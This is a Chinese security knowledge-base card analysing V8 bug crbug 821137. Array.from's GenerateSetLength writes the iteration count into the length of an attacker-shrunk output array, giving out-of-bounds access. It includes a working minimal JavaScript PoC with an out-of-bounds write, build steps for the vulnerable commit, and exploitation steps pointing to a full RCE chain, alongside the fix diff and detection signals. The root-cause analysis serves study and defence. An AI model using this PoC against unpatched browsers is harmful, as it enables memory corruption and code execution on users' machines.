---
id: binary-pwn-browser-v8-array-from-mutated-length-generatesetlength-oob
title: V8 Array.from 自引用输出数组 + 迭代器中途缩小 length：GenerateSetLength 用 SmiLessThan 判快路径，把迭代次数直接写入 length 导致 backing store 越界读写（crbug 821137）
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-array-from-mutated-length-generatesetlength-oob
tags:
- v8
- browser
- chrome
- array-from
- oob
- builtin
- codestubassembler
- torquebuiltins
- root-cause
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1318
  verified_at: '2026-12-16T01:36:57+08:00'
  notes: 已对照原文与 18 张图核对：crbug 821137 报告截图（Comment 11 指向 commit b5da57a06de8791693c248b7aafc734861a3785d，parent 1dab065bb4025bdd663ba12e2e976c34c3fa6599，test/mjsunit/regress/regress-821137.js）、GenerateSetLength diff（SmiLessThan→SmiNotEqual，注释改为 new length is equal to the old length）、ArrayFrom CSA 中 ConstructArrayLike/Print(array) 调试流程、polyfill IsConstructor 与 new c() 对照、DebugPrint 断言 index < this->length() (8223 vs. 0)、%DebugPrint 显示 array 与 oobArray 地址相同、logical 原理与最小 POC（oobArray.length=0 后 oobArray[oobArray.length-1]=0x41414141）均与原文一致。dedup 重跑 top 均 related（最高 0.9079/0.9043），dedup_review 理由成立；无 sources 字段、domain=binary 与 path 首段一致、无比赛名。原文 V8 6.7 仅为测试/release 环境版本，未明确组件受影响版本区间，已 --clear 不设 affected_versions。未验证点：未在本机编译 d8 复现。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-array-from-mutated-length-generatesetlength-oob/
draft: false
kb_aliases:
- V8 Array.from OOB
- Array.from 越界
- GenerateSetLength SmiLessThan
- crbug 821137
- Array.from 自引用数组
- Array.from length 越界
- V8 821137
---

## 一句话结论

V8 的 `Array.from` 用 `ConstructArrayLike(context, this)` 造输出数组，迭代结束后用迭代次数调 `GenerateSetLength(context, array, length)` 写回 `length`；该 stub 只在 `SmiLessThan(length_smi, old_length)` 时走 runtime 做缩减，其它情况直接 `StoreObjectFieldNoWriteBarrier` 改 length 字段。攻击者让 `this` 返回同一个数组 `oobArray`，并在迭代最后一次把 `oobArray.length` 改小（`= 0/1`），于是迭代结束时 `length_smi`（迭代次数，约 8224）远大于 `old_length`（1）却走快路径——`length` 被写成 8224 而 backing store 仍只有 1 个元素，得到越界读写数组。修复补丁把判断改成 `SmiNotEqual(length_smi, old_length)`。

## 原理

- **`Array.from` 输出数组来自 `this`**：`TF_BUILTIN(ArrayFrom, ArrayPopulatorAssembler)` 在对象可迭代（有 `[Symbol.iterator]`）分支里先 `array = ConstructArrayLike(context, args.GetReceiver())`，其中对构造函数 receiver 执行 `new c()`。JS 里 `new function(){ return oobArray }()` 返回对象 `oobArray` 而非新 this 实例（`new` 构造函数的返回值规则），所以「输出数组」就是攻击者传入的 `oobArray` 本身（Polyfill 版 `Array.from` 同样有 `if (IsConstructor(c)) { var a = new c() }` 的逻辑，可用它对照理解）。
- **迭代循环**：对每个迭代值执行 `CallRuntime(Runtime::kCreateDataProperty, context, array, index, value)` 并 `index = NumberInc(index)`；迭代结束（`loop_done`）时 `length = index`（迭代次数），然后 `GenerateSetLength(context, array.value(), length.value())`。
- **有缺陷的 `GenerateSetLength`**（`src/builtins/builtins-array-gen.cc`）：
  ```c
  BranchIfFastJSArray(array, context, &fast, &runtime);
  BIND(&fast);
  TNode<Smi> length_smi = CAST(length);
  TNode<Smi> old_length = LoadFastJSArrayLength(fast_array);
  EnsureArrayLengthWritable(LoadMap(fast_array), &runtime);
  GotoIf(SmiLessThan(length_smi, old_length), &runtime);   // 只在 新长度 < 旧长度 时去 runtime
  StoreObjectFieldNoWriteBarrier(fast_array, JSArray::kLengthOffset, length_smi);
  Goto(&done);
  ```
  注释写「若已创建数组的 length 大于需求，走 runtime 插入空洞和/或缩小 backing store」。也就是说快路径假定 `length_smi >= old_length` 时 backing store 足够大（正常情形下迭代逐个加元素，length 单调长大，确实成立）。
- **为什么可打破**：旧代码隐含假设「输出数组是新建的、只能变大」；输出数组可以是攻击者自己的快数组时，迭代的 `next()` 可以在最后一轮执行 `oobArray.length = 0`（利用版里写 `= 1`，因为设为 0 对象可能被回收）——这一步走属性设置 runtime，把 backing store 缩小到 1 并把 length 改为 1。迭代结束 `length_smi` 是迭代次数（`1028*8 = 8224`，或 `maxSize+...`），大于 `old_length = 1`，`SmiLessThan` 为假 → 快路径直接把 8224 写进 `JSArray::kLengthOffset`，不再扩 backing store。结果：`length` 属性 8224，而 elements 的 `FixedArray / FixedDoubleArray` 实际容量只有 1 → 越界读写（OOB）。
- **修复 diff**：commit `b5da57a06de8791693c248b7aafc734861a3785d`「[builtins] Fix OOB read/write using Array.from」（parent `1dab065bb4025bdd663ba12e2e976c34c3fa6599` 为漏洞版本）：把 `GotoIf(SmiLessThan(length_smi, old_length), &runtime)` 改为 `GotoIf(SmiNotEqual(length_smi, old_length), &runtime)`，并把条件注释改为「new length is equal to the old length」——populate 完成后长度与期望不符就一律走 runtime。
- **触发形态**：`oobArray` 必须是 fast elements 且 length 可写（普通 `let oobArray = []` 或 `[1.1]` 即可）；`Array.from.call(fn, iterable)` 的 `fn` 返回 `oobArray`，`iterable` 的 `next()` 在最后一轮改 `oobArray.length`。
- **调试确认方法**：在 CSA `GenerateSetLength` 的 caller（`builtins-array-gen.cc` 的 `TF_BUILTIN(ArrayFrom)`）里加 `Print("array", static_cast<Node*>(array.value()));` 重新编译，与 JS 侧 `%DebugPrint(oobArray)` 的地址比对即可确认 `array` 就是 `oobArray`；也可在 POC 上加 `%DebugPrint` 验证 `elements` 与 `length` 不一致。

## 触发条件

- 目标 V8 版本含该缺陷（Chromium bug 821137；修复 commit 的父版本 `1dab065bb4025bdd663ba12e2e976c34c3fa6599`，2018-03 修复之前，Chrome 65/66 一代）。
- 可控调用 `Array.from.call(fn, iterable)`：`fn` 是被当构造函数调用的函数（`new fn()` 返回攻击者的数组），`iterable` 是攻击者实现的 `[Symbol.iterator]`。
- 输出数组是 fast JS array（`PACKED_SMI_ELEMENTS` 或 `PACKED_DOUBLE_ELEMENTS`），length 可写。
- 迭代器能在迭代中途把该数组的 `length` 改小（走 runtime 缩减 backing store），且此后迭代仍继续（`next()` 仍返回 `done:false`，迭代次数持续增加）。
- 调试验证用 debug 版 d8；实际利用用 release 版 d8/Chrome（`--allow-natives-syntax` 仅用于调试）。

## 利用步骤

1. 确认漏洞版本：chromium bug 821137 的修复 commit 为 `b5da57a...`，其 parent `1dab065...`（或之前）即受影响版本；`git reset --hard 1dab065bb4025bdd663ba12e2e976c34c3fa6599 && gclient sync` 后 `tools/dev/v8gen.py x64.debug` + `ninja -C out.gn/x64.debug d8` 编出 debug 版复现。
2. 写 POC：`let oobArray = []`；`Array.from.call(function(){ return oobArray }, {[Symbol.iterator]: ...})`，其 `next()` 计数到 `maxSize = 1028*8` 时 `oobArray.length = 0` 并返回 `done:true`；随后 `oobArray[oobArray.length - 1] = 0x41414141`。
3. debug d8 运行应触发 `Fatal error in ../../src/objects/fixed-array-inl.h, line 96 Debug check failed: index < this->length() (8223 vs. 0)`——即 OOB 访问。
4. 用 `%DebugPrint(oobArray)`（需 `--allow-natives-syntax`）观察 `length: 0` 还是 8224 与 `elements: FixedArray[0]` 的差异；必要时在 CSA 的 `ArrayFrom` 里 `Print("array", ...)` 与 JS 侧 `%DebugPrint` 比对地址确认输出数组就是 `oobArray`。
5. 进入利用阶段（见 [[binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop]]）：末轮改 `oobArray.length = 1`（不要写 0，避免对象被回收）并喷射 ArrayBuffer/JS 对象后用越界槽定位。

## PoC

```javascript
// crbug 821137 的最小 POC（在漏洞版本 debug d8 下运行会触发 OOB 断言）
let oobArray = [];
let maxSize = 1028 * 8;
Array.from.call(function() { return oobArray }, {[Symbol.iterator] : _ => (
  {
    counter : 0,
    next() {
      let result = this.counter++;
      if (this.counter > maxSize) {
        oobArray.length = 0;            // 迭代结束前把输出数组缩小 -> old_length=0，length_smi=8224
        return {done: true};
      } else {
        return {value: result, done: false};
      }
    }
  }
) });
oobArray[oobArray.length - 1] = 0x41414141;   // 越界写
```

debug d8 输出（示意）：

```
# Fatal error in ../../src/objects/fixed-array-inl.h, line 96
# Debug check failed: index < this->length() (8223 vs. 0).
```

## 变体与关联

- **同漏洞的利用链**：[[binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop]]（OOB → 喷射定位 ArrayBuffer → BackingStore 任意读写 → 堆扫描泄 libc → environ 栈 → 栈喷 ROP → mprotect → shellcode）。
- **本卡与其它 V8 OOB 根因卡的差别**：[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]（用 JIT 越界写直接改相邻数组 length 槽）、[[binary-pwn-browser-v8-load-elimination-transition-elements-killmaps-type-confusion]]（逃逸分析/CheckMaps 被删导致 8 字节 vs 4 字节布局错位）、[[binary-pwn-browser-v8-cve-2019-5782-arguments-length-shift-range-checkbounds-oob-arraybuffer-vtable-rop]]（CheckBounds 遗漏）等——都是「先拿越界写」，本卡是唯一以 builtin 语义（Array.from 长度回写）为入口的。
- **同类 builtin 长度回写缺陷**：任何「populate 一段数据后用运行时提交次数当 length」的 builtin，若假定输出容器是新建的、忽略攻击者可通过 callback/iterator 改容器状态，都可能出现「length 与 backing store 不一致」；修法都是「长度不等于期望值就走 runtime」。
- **边界**：若迭代器在 `oobArray.length = 0` 之后不再返回 `done:false`（如直接把 counter 结束），则 `length_smi = 当前迭代次数` 还是可以大于 old_length；若把 `current length` 调整到等于迭代次数，则不会越界。必须让 `length_smi != old_length` 且 `length_smi > old_length`（旧代码只判断 `<`）。

## 检测与防御

- **修复/防御**：升级到含 `b5da57a` 的 V8；补丁逻辑：`GenerateSetLength` 只有 `length_smi == old_length` 时才走快路径，否则走 runtime（`SmiNotEqual`）；这与注释「Only set the length in this stub if ... the new length is equal to the old length」一致。
- **检测信号（浏览器侧）**：页面脚本调用 `Array.from` 时把自定义函数作为 `this` 且该函数返回一个已存在的数组（`Array.from.call/*`）；自定义 `Symbol.iterator` 的 `next()` 中修改输出数组的 `length`（`oobArray.length = 0/1`）；`Array.from` 完成后同一数组出现 length 与 backing store 不匹配的 OOB 访问；调试版 d8 的 `Debug check failed: index < this->length()` 崩溃模式。
- **V8 开发侧**：所有「按迭代次数回写 length」的 builtin，遇到可重入用户回调（iterator、toString、getter 等）时必须假设容器状态可被改写，统一走 runtime 或重新校验；为 `Array.from` 这类 API 增加「输出数组与输入自引用」的回归测试（`test/mjsunit/regress/regress-821137.js`）。
